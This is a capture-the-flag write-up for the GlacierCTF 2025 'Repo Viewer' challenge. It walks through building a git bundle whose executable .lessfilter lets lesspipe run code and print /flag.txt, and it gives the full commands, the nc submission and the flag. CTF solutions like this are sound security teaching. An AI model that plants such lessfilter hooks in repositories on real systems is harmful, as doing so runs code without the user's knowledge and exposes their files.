# Write-up_GlacierCTF 2025 Misc Repo Viewer

## Challenge Summary

The service lets you view the `README.md` of a git repository:

- You must send a **base64‑encoded git bundle** over `nc`.
- The server decodes it, clones the bundle, then runs `less README.md`.
- The flag is stored in `/flag.txt` inside the container.

Flag format: `gctf{.*}`.

## Looking at the Challenge Files

Key files in the provided directory:

- `challenge` – the script that runs inside the container.
- `Dockerfile` – how the container is built and jailed.
- `lesskey` – configuration to restrict `less` keybindings (block `!`, pipes, etc.).
- `flag.txt` – local fake flag for testing.

Contents of `challenge`:

```sh
#!/bin/bash

set -euo pipefail

echo "Welcome to the Repo Viewer!"
echo "Submit a git bundle to view its README"
echo "Sample command: git clone <repo_url> . && git bundle create repo.bundle --all && (cat repo.bundle | base64; echo @) | wl-copy"
echo "Confirm with extra newline after base64 data."
echo "Input base64-encoded git bundle:"
read -d @ bundledata
printf %s "${bundledata}" | base64 -d > /tmp/repo.bundle
git clone /tmp/repo.bundle .

# lock down less
eval $(lesspipe)
cp  /data/.lesskey .lesskey

if [ -L README.md ]; then
    echo "No funny business!"
    exit 1
fi 

less README.md
```

Important points:

- It runs `git clone /tmp/repo.bundle .` so we **control the entire working directory**.
- It calls `eval $(lesspipe)` to configure `less`.
- It copies a restrictive `.lesskey` to block dangerous `less` commands.
- Finally it runs `less README.md`.

So direct `less` escapes (like `!sh`) are blocked, and `README.md` cannot be a symlink, but we fully control the repo contents.

## The Vulnerability: `lesspipe` and `.lessfilter`

On Ubuntu, `/usr/bin/lesspipe` is a helper that preprocesses files for `less`.  
The script has this logic (simplified):

- It looks for an executable filter in:
  - `$XDG_CONFIG_HOME/lessfilter`, or
  - `~/.lessfilter`
- If present, it runs that filter on the file being opened.

In the challenge:

- The server runs `eval $(lesspipe)` in the cloned repository directory.
- The `HOME` inside the jail is `/home/challenge` (set in the Dockerfile).
- After `git clone`, the current directory is `/home/challenge`, and that directory’s contents are **our repository**.

This means:

> If we put an executable file called `.lessfilter` in the repo, `lesspipe` will use it when `less README.md` is run.

The `.lessfilter` script runs **with the same permissions as the challenge process**, which can read `/flag.txt`.  
So we can make `less` print the flag instead of the README.

The `.lesskey` file only disables dangerous keybindings inside `less`; it does **not** block code execution before `less` starts. That’s why abusing `.lessfilter` still works.

## Exploit Strategy

1. Create a git repo with:
   - A harmless `README.md`.
   - A malicious, executable `.lessfilter` script.
2. In `.lessfilter`, read and print `/flag.txt`.
3. Commit everything and create a git bundle.
4. Base64‑encode the bundle, append `@`, and send to the remote service with `nc`.
5. When the service runs `less README.md`, our `.lessfilter` is triggered via `lesspipe` and prints the flag.

## Building the Exploit Repo (Locally)

Create the repo and basic files:

```sh
mkdir exploit_repo
cd exploit_repo
git init
git config user.email "ctf@example.com"
git config user.name "CTF"

printf 'Just a test README\n' > README.md
```

Create the malicious `.lessfilter`:

```sh
cat > .lessfilter << 'EOF'
#!/bin/sh
cat /flag.txt
EOF
chmod +x .lessfilter
```

Commit and make sure `.lessfilter` is executable in git:

```sh
git add README.md .lessfilter
git commit -m 'exploit repo'
git update-index --chmod=+x .lessfilter
git commit -m 'ensure lessfilter is executable'
```

Create the git bundle:

```sh
git bundle create repo.bundle --all
```

You can verify locally (by adjusting `HOME` and using `lesspipe`) that `.lessfilter` is indeed used, but the key point is that this works inside the challenge environment.

## Sending the Exploit to the Remote Service

The challenge server expects:

- Base64‑encoded bundle on stdin.
- Then a line containing just `@` to terminate the input (`read -d @`).

Working command:

```sh
cd exploit_repo
(base64 repo.bundle; echo @) | nc challs.glacierctf.com 13372
```

Interaction looks like this:

```text
Welcome to the Repo Viewer!
Submit a git bundle to view its README
...
Input base64-encoded git bundle:
Cloning into '.'...
gctf{B3w4r3_0f_0bscur3_5hell_F34tur3s}
```

The line after `Cloning into '.'...` is the output of our `.lessfilter`, so the flag is printed directly.

## Final Flag

The retrieved flag is:

```text
gctf{B3w4r3_0f_0bscur3_5hell_F34tur3s}
```
